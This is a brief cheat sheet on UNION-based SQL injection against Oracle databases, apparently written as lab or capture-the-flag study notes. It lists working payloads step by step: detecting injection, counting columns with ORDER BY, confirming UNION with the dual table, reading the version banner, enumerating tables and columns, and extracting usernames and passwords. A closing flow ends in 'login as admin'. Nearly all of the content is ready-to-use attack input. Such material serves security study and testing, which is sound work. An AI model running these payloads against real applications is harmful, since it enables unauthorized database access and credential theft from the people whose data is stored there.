# SQL Injection — Oracle

Tags: `#sqli` `#oracle`

---

## Key Difference: Oracle Requires a Table

MySQL:
```sql
SELECT 1,2,3
```

Oracle:
```sql
SELECT 1,2 FROM dual
```

Oracle requires a table in `FROM`. Use `dual` as a dummy table.

---

## 1. Detect SQLi

```
'
"
```

Error or unexpected behavior → possible SQLi.

---

## 2. Count Columns

```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
```

When it errors → you exceeded the column count.

---

## 3. Confirm UNION

```sql
' UNION SELECT NULL,NULL FROM dual--
```

---

## 4. Identify Oracle Version

```sql
' UNION SELECT banner,NULL FROM v$version--
```

Expected output:
```
Oracle Database 11g Express Edition
PL/SQL Release
TNS for Linux
```

---

## 5. Enumerate Tables

```sql
' UNION SELECT table_name,NULL FROM all_tables--
```

Look for: `USERS_XXXX`, `ACCOUNTS_XXXX`, `MEMBERS_XXXX`

---

## 6. Enumerate Columns

```sql
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS_XXXX'--
```

---

## 7. Extract Credentials

```sql
' UNION SELECT USERNAME_XXXX,PASSWORD_XXXX FROM USERS_XXXX--
```

---

## Mental Flow

```
SQLi detected
→ ORDER BY
→ UNION SELECT NULL,NULL FROM dual
→ v$version (identify Oracle)
→ all_tables
→ all_tab_columns
→ extract credentials
→ login as admin
```

---

## Oracle vs MySQL Quick Reference

| Feature | MySQL | Oracle |
|---|---|---|
| Version | `version()` | `v$version` |
| Tables | `information_schema.tables` | `all_tables` |
| Columns | `information_schema.columns` | `all_tab_columns` |
| Dummy table | Not needed | `FROM dual` |
| Comment | `-- -` | `--` |
